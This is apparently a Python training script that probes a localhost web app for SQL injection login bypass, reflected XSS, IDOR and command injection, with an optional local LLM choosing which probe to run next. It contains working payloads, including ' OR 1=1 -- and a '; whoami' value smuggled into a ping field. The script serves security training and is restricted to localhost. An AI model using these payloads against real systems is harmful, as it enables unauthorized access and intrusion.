from __future__ import annotations

import argparse
import json
import random
import re
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any
from urllib.parse import urlparse

import requests


TARGET = "http://127.0.0.1:5000"


@dataclass(frozen=True)
class ProbeResult:
    name: str
    status_code: int
    url: str
    finding: str
    evidence: str


def enforce_local_target(target: str) -> None:
    parsed = urlparse(target)
    if parsed.scheme not in {"http", "https"} or parsed.hostname not in {"127.0.0.1", "localhost", "::1"}:
        raise SystemExit("This training attacker only supports localhost targets.")


def summarize_response(name: str, response: requests.Response, finding: str) -> ProbeResult:
    text = re.sub(r"\s+", " ", response.text)[:180]
    return ProbeResult(name, response.status_code, response.url, finding, text)


def probe_home(session: requests.Session, target: str) -> ProbeResult:
    response = session.get(f"{target}/", timeout=5)
    return summarize_response("baseline-home", response, "Baseline reachability check")


def probe_sql_login_bypass(session: requests.Session, target: str) -> ProbeResult:
    response = session.post(
        f"{target}/login",
        data={"username": "' OR 1=1 --", "password": "irrelevant"},
        allow_redirects=False,
        timeout=5,
    )
    finding = "Potential SQL injection login bypass" if response.status_code in {302, 303} else "No login bypass observed"
    return summarize_response("sql-login-bypass", response, finding)


def probe_reflected_xss(session: requests.Session, target: str) -> ProbeResult:
    payload = "<script>alert(1)</script>"
    response = session.get(f"{target}/search", params={"q": payload}, timeout=5)
    finding = "Reflected XSS payload echoed" if payload in response.text else "XSS payload not reflected verbatim"
    return summarize_response("reflected-xss", response, finding)


def probe_idor_customer(session: requests.Session, target: str) -> ProbeResult:
    response = session.get(f"{target}/customers/1", timeout=5)
    finding = "Customer record reachable without authentication" if response.status_code == 200 else "Customer record protected or absent"
    return summarize_response("idor-customer", response, finding)


def probe_command_injection_marker(session: requests.Session, target: str) -> ProbeResult:
    payload = "127.0.0.1; whoami"
    response = session.post(f"{target}/tools/ping", data={"host": payload}, timeout=5)
    finding = "Command injection marker accepted by diagnostic tool" if payload in response.text else "Command marker blocked or sanitized"
    return summarize_response("command-injection-marker", response, finding)


PROBES: dict[str, Callable[[requests.Session, str], ProbeResult]] = {
    "baseline-home": probe_home,
    "sql-login-bypass": probe_sql_login_bypass,
    "reflected-xss": probe_reflected_xss,
    "idor-customer": probe_idor_customer,
    "command-injection-marker": probe_command_injection_marker,
}


def choose_with_llm(history: list[dict[str, Any]], model: str) -> str:
    from openai import OpenAI

    client = OpenAI(base_url="http://localhost:11434/v1", api_key="ollama")
    prompt = f"""
You are selecting the next probe for a localhost-only web security training lab.
Return only JSON with this shape: {{"probe": "<name>"}}.
Allowed probe names: {", ".join(PROBES)}.
Recent history: {json.dumps(history[-8:], ensure_ascii=False)}
"""
    response = client.chat.completions.create(
        model=model,
        messages=[{"role": "user", "content": prompt}],
        temperature=0.4,
    )
    content = response.choices[0].message.content or ""
    match = re.search(r"\{.*\}", content, re.S)
    if not match:
        return random.choice(list(PROBES))
    try:
        selected = json.loads(match.group(0)).get("probe", "")
    except json.JSONDecodeError:
        return random.choice(list(PROBES))
    return selected if selected in PROBES else random.choice(list(PROBES))


def run(rounds: int, target: str, delay: float, use_llm: bool, model: str) -> None:
    enforce_local_target(target)
    history: list[dict[str, Any]] = []
    session = requests.Session()
    print(f"[Attacker] localhost training target: {target}")
    for index in range(rounds):
        probe_name = choose_with_llm(history, model) if use_llm else list(PROBES)[index % len(PROBES)]
        result = PROBES[probe_name](session, target)
        event = result.__dict__
        history.append(event)
        print(json.dumps(event, ensure_ascii=False))
        time.sleep(delay)


def main() -> None:
    parser = argparse.ArgumentParser(description="Localhost-only web security training attacker.")
    parser.add_argument("--target", default=TARGET)
    parser.add_argument("--rounds", type=int, default=5)
    parser.add_argument("--delay", type=float, default=1.0)
    parser.add_argument("--use-llm", action="store_true")
    parser.add_argument("--model", default="llama3")
    args = parser.parse_args()
    run(args.rounds, args.target.rstrip("/"), args.delay, args.use_llm, args.model)


if __name__ == "__main__":
    main()
